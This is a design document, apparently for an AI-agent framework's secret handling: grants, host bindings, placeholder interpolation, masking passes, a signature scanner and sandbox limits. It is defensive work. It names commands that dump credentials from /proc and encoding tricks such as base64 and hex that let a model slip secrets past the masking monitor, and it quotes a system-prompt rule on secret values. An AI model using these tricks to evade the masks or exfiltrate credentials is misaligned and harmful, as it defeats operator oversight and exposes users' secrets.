3. **`save_secret` capture** (`src/secret_capture.c`) — a tool call that will *return* a credential (generating a GitHub API key, reading a token endpoint) names it on the call: `web_fetch`/`shell_exec`/`js_eval` accept `save_secret: "NAME"` plus optional `save_secret_path: "$.token"` (JSON path via `json_extract`; omitted = whole trimmed result). The value is extracted from the RAW result before any masking, stored encrypted (`source='captured'`), and every occurrence in the result is masked to `{{SECRET:NAME}}` — the plaintext never enters the context window. Existing names are refused (no clobbering), error results are skipped, extractions over 8KB are rejected with a note.

**Per-call snapshot, not a cached array.** `secrets_snapshot(db, env_base, env_count)` (`src/secret_store.c`) merges the immutable env-collected base (`g_tool_setup->secrets`, fixed for the process lifetime) with a *fresh* `db_secrets_load()` read on every dispatch call — env wins on a name collision. Only the agent's granted subset of it is used for anything but masking ([Using a secret is a grant](#using-a-secret-is-a-grant)). This is why a secret created mid-turn is usable on the agent's very next tool call: nothing caches the DB read, and nothing mutates the borrowed env array (`tool_thread.h`'s "immutable post-setup" contract for `AgentSetup.secrets` holds). `EXEC_THREAD` tools re-snapshot on their own thread's db handle rather than receiving the dispatch-scoped snapshot, which wouldn't outlive the async thread.

**No status column.** Every row in the store is a real secret someone meant to put there; all of them participate in masking, and each is interpolated only for agents granted it. A secret with zero `secret_hosts` rows is denied on first use, however it was born. (A `status='pending'` column once marked scanner-quarantined captures; it was dropped in schema v20 when quarantine was removed — pending rows fed the deinterpolation mask and false positives corrupted every later tool result.)

### Using a secret is a grant

An agent may have a secret interpolated into, or delivered to, a tool call
only if it holds a live grant for it: `grants` row `kind='secret'`,
`value=<name>` (schema v60; plan v0.8 decisions 16/17). The rule is by
name, so it covers stored secrets and `CCLAW_SECRET_*` environment secrets
alike. `scope='system'` secrets (provider keys) are outside it entirely: they
never enter the snapshot and no grant can name one.

- **Where it is enforced.** `dispatch_tool()` takes the per-call snapshot
  (every loaded secret) and derives the agent's granted subset
  (`secrets_granted()`, `src/secret_store.c`, a fresh grants read per call).
  Only that subset interpolates `{{SECRET:X}}` (inline tools and the shell
  and js runners), is delivered as `CCLAW_SECRET_X` to a shell child, narrows
  egress to bound hosts, and is shipped (with its bound hosts) to the js child
  for fetch-boundary resolution. Cron scripts get the subset for the job's
  agent. A call that names an ungranted secret is refused at the gate, before
  anything can park (gate step 5a above), with the way to ask. **Masking is
  not gated**: results are masked with every known value, so a secret an
  agent may not use is still never shown to it.
- **Two gates, independent.** The grant says *who* may use a secret; its
  `secret_hosts` bindings say *where* it may be sent. Both apply to every
  call; neither replaces the other.
- **New secrets.** A secret the operator adds (`cclaw secret set`) is usable
  by no agent until granted (`cclaw secret grant NAME <agent>`, the dashboard's
  grant form with kind `secret`, or an approved `request_config`
  `grants.secrets`). A secret an agent captures (`save_secret`) or mints
  (`secret_create`) is granted to that agent — `source='capture'`, in the
  same transaction as the store (`db_secret_capture`) — and to nobody else.
- **Sub-agents.** `create_agent` / `update_agent` / `clone_from` apply the
  ordinary creator-subset rule to `kind='secret'` like every other kind: a
  child may use only secrets its creator may use.
- **What an agent sees.** `search_config` lists the secrets granted to the
  agent (`secrets:` in its grants) and the bindings of those secrets only;
  other secrets are not mentioned.
- **Upgrade.** v60 granted every existing agent every secret it could use
  before (`source='migration'`): each `scope='agent'` row, each
  `secret_hosts` name with no row (an environment secret), and each
  `CCLAW_SECRET_*` name in the migrating process's environment (an
  environment secret with no binding was still usable through
  `$CCLAW_SECRET_X`, and only the daemon's environment knows it exists).
- **Removal.** `db_secret_rm` / `cclaw secret rm` deletes the row, its
  bindings and its grants in one transaction (no foreign key exists to
  cascade from: environment secrets have no row).

**Three orthogonal axes.** Secret access is a *grant* — do not collapse it into the sandbox:

| Axis | Mechanism | Question it answers |
|------|-----------|---------------------|
| Stored | storage provider (DB / keychain) or the daemon's environment | does cclaw hold the value at all? |
| Granted | `grants` kind `secret` | which agents may *use* it? |
| Bound | `secret_hosts` | which hosts may it be *sent to*? |

`agents.sandbox` governs the sandbox (files, network, rlimits) — what a compromised agent can *do*, not which secrets it may use. The axes compose (an `offline` agent granted a secret still reaches no host) but must stay independent: never gate secret access on the sandbox.

### Storage providers (design — not yet implemented)

The planned interface is a thin provider abstraction — `secret_resolve(name)` / `secret_list()` — so the broker (resolve / inject / mask / scope) never knows where a value came from. Today, secrets are stored in cclaw.db's `secrets` table via `db_secret_set()` / `db_secrets_load()` / `db_secret_get_system()`, and reach tool children as `CCLAW_SECRET_*` env vars.

| Provider | Status | Key protection |
|----------|--------|----------------|
| cclaw.db ChaCha20 (`secrets` table) | #1, default | key file on disk (chmod 600) — see [key-protection ceiling](#secret-storage) |
| OS keychain (libsecret / macOS Keychain / Windows CredMan) | future | OS-managed, hardware-backed where available |
| User's existing password manager | future | owned by the PM |

A keychain or PM provider slots in **without touching the DLP layer** — the broker calls the same two functions. One unavoidable constraint holds for every provider: even a hardware-backed secret must be pulled into process memory transiently for injection and masking. "Value never lives in cclaw" can only mean *never persisted by cclaw, held only for the duration of a turn.*

### DLP is flag + redact only (no quarantine)

When a credential appears where it shouldn't — a user pastes one in chat, a tool result leaks one — the AC scanner **redacts** it to `[SECRET_DETECTED:<rule_id>]` and appends a one-line note naming the sanctioned capture paths (`save_secret` for the agent, `cclaw secret set` for the operator). The scanner never writes to the secret store.

An earlier design ("quarantine") captured scanner hits into the store as `PENDING_<RULEID>_<n>` secrets instead of shredding them. It was removed (2026-07-11) after a false-positive cascade in production: the heuristic scanner minted "secrets" from ordinary source-code fragments, every minted row became a trusted masking pattern applied to all future text, and each masking pass created new scanner bait (`{{SECRET:{{SECRET:...`). The structural lesson stands: **a pattern-matcher must never gain write access to the trust anchor it feeds.** Capture is now always explicit and named — `save_secret` covers the "agent retrieves a key" flow better than ambush-capture did (real name, no junk rows), and a paste-in-chat is redacted with instructions rather than silently stored.

Open questions deferred: secret TTL/rotation, audit trail of per-agent access, multi-secret OAuth transactions.

## DLP Pipeline: Resolve / Inject / Mask

Every piece of text that crosses a trust boundary goes through a consistent three-verb pipeline. The verbs always run in this order; never skip one, never reorder.

```
                   ┌─────────────────────────────────────┐
                   │         CONTEXT WINDOW               │
                   │   (entries table, LLM messages)      │
                   │                                       │
                   │  Placeholders only: {{SECRET:name}}  │
                   │  No raw secret values ever stored     │
                   └──────────┬──────────────┬────────────┘
                              │              │
                   [INJECT]   │              │  [MASK]
                              ▼              ▼
                   ┌──────────────────────────────────────┐
                   │         TRUST BOUNDARY                │
                   │  tool dispatch / shell fork / inbox   │
                   └──────────────────────────────────────┘
                              │
                   [RESOLVE]  │
                              ▼
                   ┌──────────────────────────────────────┐
                   │         SECRET STORE                  │
                   │  secrets table + CCLAW_SECRET_* env   │
                   └──────────────────────────────────────┘
```

### Resolve

`shell_secrets_collect()` (`src/tool_shell.c`) scans `environ` for `CCLAW_SECRET_*` at process startup, copies each name and value into a `ShellSecret[]` array, and unsets the variable. On every dispatch call, `secrets_snapshot()` merges this array with a fresh read of the `secrets` table (see [Secret Store](#secret-store)).

Minimum value length: 8 chars. Shorter values are skipped with a warning — they are both weak secrets and dangerous to mask (too many innocent matches in output).

Env-collected values live in process memory for the process lifetime. DB-loaded values live for one dispatch call. Neither is written to any log or DB column.

### Inject

Before a tool handler runs, `secret_interpolate()` replaces `{{SECRET:name}}` in the tool arguments with the real value. The interpolated string is a transient local passed to the handler and freed immediately; the persisted tool-call arguments (`tc->arguments`) keep the placeholder, so context/history never holds the value.

Injection is restricted to tools that actually exec with credentials (`ToolRecipe.needs_interp` and the shell and js runners — `shell_exec`, `js_eval`, every JS extension tool including `web_fetch`). Tools that only read files or query the DB don't need it and don't get it. The js child has a second, child-side resolution site for placeholders the parent can't see (file bodies, runtime-built strings) — see [JS Secret Resolution](#js-secret-resolution-fetch-boundary).

**Two delivery channels into a shell child** (both available; pick by quoting context):

| Channel | How the model writes it | Where the value lands |
|---------|------------------------|------------------------|
| Placeholder interpolation | `curl -H 'Bearer: {{SECRET:X}}'` | the value, substituted into the **command string / `/bin/sh` argv** |
| Env injection | `curl -H "Bearer: $CCLAW_SECRET_X"` | `CCLAW_SECRET_<NAME>=<value>` in the child **env**, stripped before any grandchild |

Placeholder interpolation is the **primary** channel: it is robust to quoting. Note the single-quote case — `'Bearer: {{SECRET:X}}'` interpolates correctly, but `'Bearer: $CCLAW_SECRET_X'` would **not** expand (single quotes suppress shell expansion). Env injection is a secondary mechanism for tools that read credentials from the environment, not an interchangeable alternative.

**Env injection is scoped to referenced, granted secrets.** A shell child receives `CCLAW_SECRET_<NAME>` only for environment secrets the agent is granted whose `$CCLAW_SECRET_<NAME>` token actually appears in the command (`shell_filter_secrets()`); a reference to an ungranted one is refused at the gate. (Env delivery carries environment secrets only, and is not narrowed by bindings — a `$CCLAW_SECRET_X` reference is not a `{{SECRET:X}}` placeholder, so `call_egress_build` does not see it.) Secrets used via `{{SECRET:NAME}}` are already interpolated into the command and get no env var. This is least-privilege: without it, every command would carry the agent's entire scoped credential set, and a single `cat /proc/self/environ` would dump them all.

**Why argv exposure of the in-use secret is bounded, not a hole.** A secret the command *uses* must be plaintext somewhere in that process — argv (`/proc/self/cmdline`), env (`/proc/self/environ`), or its heap. You cannot hide a value from the command that consumes it. What matters is not "can the child read it" but two containment properties, both of which hold:

- **It can't get back into the model's context.** A `... ; cat /proc/self/cmdline` leak is masked by `tool_result_postprocess()` *before* the result reaches the context window — the model only ever sees `{{SECRET:NAME}}`, never the plaintext. Defeating this requires the model to *encode* the value inside the command (`| base64 | rev`) so the known-value mask misses it — the documented "accidental, not determined-adversary" limit.
- **It can't leave to an attacker.** The shell child runs in `CLONE_NEWNET`; its only route out is the credential proxy, which applies the call's host rules (narrowed to the secret's bound hosts when the call carries a secret). An encoded value still can't be POSTed anywhere off-allowlist.

Other processes in the sandbox cannot read it either (PID namespace + fresh `/proc`). No built mechanism denies the plaintext to the child entirely. Proxy-side header injection would (the proxy adds the auth header at the network boundary, so the value never enters argv, env or heap), but it is not built ([shell-networking.md](shell-networking.md), Non-Goals). Interpolation stays necessary for non-network uses in any case (a CLI password prompt, a token written to a config file).

### Mask

After a tool handler returns (and on all inbound user messages), two masking passes run in order, both inside `tool_result_postprocess()` — the **single masking chokepoint** for every tool. There is no per-tool masking; `shell_exec`, `web_fetch`, and `js_eval` all converge here so they get identical treatment.

**Pass 1 — Known-value mask** (`secret_deinterpolate`):
- Scans output for literal secret values **plus their base64- and URL-encoded variants**
- Replaced with `{{SECRET:name}}` so the model can re-reference on the next turn if needed
- Longest secret first to avoid partial matches on shared substrings

**Pass 2 — AC pattern scan** (`secret_scan` / `secret_scan_redact`):
- Catches secrets that leaked through output but weren't in the known store (e.g. a token from a `git config` dump, a key from an `.env` file read)
- O(n) single pass, no backtracking — see Secret Scanner section below
- Findings replaced with `[SECRET_DETECTED:<rule_id>]`

The token difference is by design: pass 1 *knows which secret it is* → re-referenceable `{{SECRET:name}}`; pass 2 only matched a *signature* → opaque `[SECRET_DETECTED:rule]`.

Both passes run before `entry_append` (tool results) and before `inbox_insert` (user messages). Nothing enters the entries table or context window without going through both.

### Per-tool flow

`shell_exec` interpolates in the parent and carries the value through two processes; the value lives only in transient process memory and never on the persisted path ([tool-execution-model.md](tool-execution-model.md)):

```
tool_call args (placeholder)  ──► persisted to entries (placeholder kept)
   │
   ▼ parent: secret_interpolate → resolved command in the request blob
   │   fork + execve  cclaw --run-tool  (broker; no key, no DB)
   │      ▼ fork (sandbox child)  →  execl /bin/sh -c  (value in argv)
   │      stdout/stderr ─► pipe ─► broker frames the raw output
   │   broker wipes its copy of the blob after the fork
   ▼ parent drains fd 3
     tool_result_postprocess  ──►  deinterpolate (→ {{SECRET:name}}) + AC scan
     entry_append (masked)
```

Both credential runners run via the `--run-tool` broker (re-exec'd child, namespace-sandboxed) and share the parent chokepoint, so they behave uniformly:

| Tool | runner | interp site | known-value token | base64/URL masked | re-referenceable |
|------|---------|-------------|-------------------|-------------------|------------------|
| `shell_exec` | EXEC_SHELL | parent | `{{SECRET:name}}` | yes | yes |
| `js_eval`, extension tools (`web_fetch`) | EXEC_JS | parent (args) + child fetch boundary (file bodies) | `{{SECRET:name}}` | yes | yes |

### Chokepoints

| Text source | Resolve | Inject | Mask pass 1 | Mask pass 2 |
|-------------|---------|--------|-------------|-------------|
| User message (CLI/channel) | — | — | yes | yes |
| Tool args (outbound) | yes | yes | — | — |
| Tool result (inline) | — | — | yes | yes |
| Tool result (forked shell) | — | — | yes | yes |
| JS eval output | — | — | yes | yes |
| inbox message (channel inbound) | — | — | yes | yes |
| JS http_request (url/headers/string body/form strings, child-side) | yes | yes | — | — |

The rule: **anything heading into entries goes through both mask passes (`tool_result_postprocess`, `src/secret_interp.c`); anything heading into a tool exec goes through inject.** Sanitize-on-write is the invariant — the LLM payload is assembled straight from `entries` with no outbound scan, so every write path into entries must either run the mask passes or be derived from content that already did (model output, sub-agent results are clean by induction). Text a hook script or `session_condense` writes into a session (summaries, notes, replaced results, rewritten messages and arguments) runs the same chain and is refused on a hit, never stored masked ([turn-edit.md](turn-edit.md#rejected-whole)).

## Secret Scanner (AC-based Content DLP)

The AC scanner is the second masking pass — it catches secrets the known-value mask couldn't, because they were never stored (a token embedded in a cloned repo, credentials echoed from a subprocess).

### How it works

1. **Aho-Corasick automaton** — keywords compiled into a compressed state machine at build time (from `vendor/gitleaks.toml`). ~335 states, ~35 columns (vs 128 in a naive dense table). O(n) single-pass scan, zero heap allocation. Exact counts live in `src/secret_scan_ac.h` (`SCAN_AC_STATES`, `SCAN_AC_COLS`) and `src/secret_scan_rules.h` (`SCAN_RULE_COUNT`) — regenerated by `scripts/gen_secret_scan.py`, so consult those headers for current values.
2. **Case folding** — scan folds uppercase to lowercase at scan time (`b |= 0x20`); the column remap (`scan_ac_col[128]`) maps both cases to the same column, so uppercase variants are caught without separate rules.
3. **Prefix validation** — on AC match, verify the tail chars match expected charset and length (e.g., `AKIA` + 16 uppercase alphanums).
4. **Case re-check** — case-sensitive rules (e.g. Twilio `SK`) re-verify exact bytes via `strncmp` after the case-insensitive AC prefilter. The AC table is a prefilter only; it never loosens a case-sensitive rule.
5. **Contextual detection** — for generic keywords (`token`, `password`, `api_key`), check for assignment pattern within 30 chars and entropy > 3.5 bits/byte.
6. **Entropy** — Shannon entropy `H = -Σ p(x) log₂ p(x)` over the matched tail. Separates `AKIAIOSFODNN7EXAMPLE` (high entropy, random-looking) from `mypassword` (low entropy, English-like). Entropy is capped at `log₂(tail_max)` — a rule can't demand more bits than the tail length allows distinct symbols.
7. **Redaction** — `secret_scan_redact()` replaces matched regions with `[SECRET_DETECTED:<rule_id>]`; `tool_result_postprocess` appends a one-line note pointing at the sanctioned capture paths (`save_secret` / `cclaw secret set`). Findings inside `{{SECRET:...}}` placeholders are dropped — already-masked regions are never re-scanned into nested garbage.

### Why AC can't replace known-value masking

The AC scanner detects secrets **by signature** — a distinctive prefix, charset, entropy floor. A user's personal password has no signature: no prefix, often low entropy, no fixed length. It is structurally undetectable by pattern. The known-value mask (pass 1) handles user passwords because cclaw already *has* the value; it scans for the literal string. The two passes are complementary, not redundant:

| | Catches | Mechanism |
|---|---------|-----------|
| Known-value mask | secrets cclaw stored | literal/encoded substring match |
| AC pattern scan | secrets cclaw never saw | signature match |

### Limits of the AC scanner

- **Short/common values are undetectable.** The entropy floor and minimum tail length exist precisely because short values match too much innocent text. A 6-char password can't be reliably distinguished from a word. This is a fundamental limit, not a bug.
- **Encoding evasion.** The scanner catches raw, base64, and URL-encoded variants of known secrets (in the known-value pass) and signature-matching patterns (in the AC pass). Hex encoding, gzip, character splitting, or hashing evade both. The scanner catches *accidental* leakage, not deliberate exfiltration by the model.
- **The model learns secret names through conversation.** If the user says "log into Gmail using GMAIL_PASSWORD", the model knows that name exists. That's expected — the model needs the name to write the placeholder. The security property is that the *value* never enters context, not that the name is hidden.

### Coverage

~73 rules curated from gitleaks (AWS, GCP, Azure, GitHub, GitLab, Anthropic, OpenAI, Slack, Stripe, Twilio, Vault, npm, PyPI, private keys, JWTs, etc.). See `src/secret_scan_rules.h` for the current count (`SCAN_RULE_COUNT`).

Regenerate: `python scripts/gen_secret_scan.py` from `vendor/gitleaks.toml`.

## {{SECRET:name}} Interpolation

Secrets are referenced by placeholder in the LLM context. The full round-trip:

```
LLM writes:  curl -H "Authorization: Bearer {{SECRET:GITHUB_TOKEN}}" ...
cclaw does:  interpolate → execute → deinterpolate → AC scan → store
Stored:      curl -H "Authorization: Bearer {{SECRET:GITHUB_TOKEN}}" ...
```

The actual value **never enters the entries table or context window**.

- `secret_interpolate()` — replaces `{{SECRET:X}}` with real value before tool exec
- `secret_deinterpolate()` — replaces secret values (raw + base64 + URL-encoded) back to `{{SECRET:X}}`, longest first
- AC scanner — catches any other secrets that leaked through output
- All three run in `tool_result_postprocess()`, the single masking chokepoint shared by every tool

Tell the LLM about operator-provisioned secrets in the system prompt:
> You have these secrets available: `{{SECRET:GITHUB_TOKEN}}`, `{{SECRET:NPM_TOKEN}}`.
> Use `{{SECRET:name}}` in tool arguments. Never write actual secret values.

User-provided credentials don't need to be listed in the system prompt — the user will tell the model the name when they ask it to perform a task ("log in using GMAIL_PASSWORD"). The model then writes `{{SECRET:GMAIL_PASSWORD}}` in the tool argument exactly as it would for any other secret.

## JS Secret Resolution (fetch boundary)

The js child has **two resolution sites**, one rule:

- **Tool arguments** (a `js_eval` call's `code`/`args`, an extension tool's arguments, extension `config` values) — interpolated by the daemon parent before the child is spawned, exactly like `shell_exec`. Persisted args keep the placeholder.
- **Everything else** — placeholders in a `.qjs` **file body** (workspace scripts, promoted extension handlers, cron scripts), or in strings the script builds at runtime — resolve in the child **at the `http_request()` boundary**: url, headers, a string body and the string values of a multipart `form` are scanned just before the request is handed to curl. A byte body (`Uint8Array`), a `body_file` and the files of a multipart upload are sent as they are and never scanned: a workspace file is not a way to inject a secret, and a binary payload must go out unchanged. File bytes are never rewritten on disk, and the resolved string exists only in the C call that sends it.

Fail-loud, both sites: a placeholder naming no loaded secret is a hard error (parent gate for args; a thrown JS `TypeError` at the fetch call site for everything else) — never a literal pass-through, which is how a placeholder used to reach a remote API as the credential and misdiagnose as "invalid key" (the Aug 2026 Tiingo 403 / Alpaca 401 class).

**Binding enforcement travels with the value.** Every secret resolved into a request must be bound (`secret_hosts`) to the request's host — the same rule the daemon's gate enforces on a call's `url` argument. The parent ships only the secrets the agent is granted, each with its bound-host list, in the `--run-tool` blob (the child has no DB) — so a file body naming an ungranted secret fails as an unknown name; an unbound secret or an unmatched host throws before anything is sent, pointing at `request_config` (`secret_bindings`). A loaded-but-unused secret constrains nothing.

Writing a placeholder **into** a file (`file_write`) is always legal — a file is a document, not a resolution site; the placeholder resolves (or errors) later, when the script fetches. Shell script files are deliberately NOT covered: a `{{SECRET:x}}` inside a `.sh` file executed by `shell_exec` does not resolve — shell files use `$CCLAW_SECRET_X` env injection instead.

### Trust-model rationale (and a rejected design)

Keeping values out of the QuickJS heap is **not a goal**. The trust model's hard boundaries are (1) values never enter the context window or DB (the mask chokepoint) and (2) values never travel to unapproved hosts (netns + proxy + bindings). The child — shell or js — is model-authored code running *with* the credential; it is trusted to see what it uses, the same way `shell_exec` holds plaintext in argv today. Parent-side interpolation of args (value in the JS source/heap) is therefore fine; the fetch-boundary resolver exists for **uniform placeholder ergonomics** (files, cron, built strings), not heap hygiene.

A `SECRET("name")` opaque-handle design (native binding returning a name-only handle, C-side `crypto.hmac` primitives taking the handle, a grant-gated `.reveal()`) was fully specced and **rejected** (2026-08-22): it existed to serve a heap-avoidance goal the trust model does not have, at the cost of new API surface. If a signing scheme (SigV4, webhook HMAC) needs a raw key inside a computation, interpolate it via args — sanctioned — or extend the proxy to sign at the network boundary, which would be the one mechanism that genuinely denies the child the plaintext.

The js child does have plain `crypto.hash` / `crypto.hmac` (`src/qjs_crypto.c`, over values the script already holds). They are **not a resolution site**: a `{{SECRET:name}}` passed to them is hashed as its text. So a placeholder that reached the script from a file body — where it is meant to resolve only at `http_request()`, under the secret's host binding — cannot be turned into a digest or a signature of the secret and carried to some other host. Signing with a secret therefore takes the sanctioned path: the placeholder in the call's args, interpolated by the parent before the script runs. That changes nothing above: a script that holds a key in its args could already compute an HMAC of it in plain JS.

## Sandbox

`agents.sandbox` names a row of the `sandboxes` table (levels for
files and network, plus limits) that every `--run-tool` child (shell, js,
file) is planned against. The model, the planner and the fail-closed rule live
in [sandbox.md](sandbox.md); this section keeps only the points that
concern secrets.

- It governs the sandbox only. It never gates a tool, a host or a secret ([trust.md](trust.md#the-invariant)).
- A name with no row is refused (`sandbox_load`, `src/sandbox.c`; the planner refuses every child call), never read as `standard`.
- **`.cclaw_key` and the DB family are out of reach under every files level but `open`**: outside the mount set, masked if a bind would show them, and under the path check (`FE_CODE`) refused by resolved path and by inode. A path grant that would expose either is refused at grant time. Files `open` (sandbox `none`) is exposed by construction. See [Secret Storage](#secret-storage).
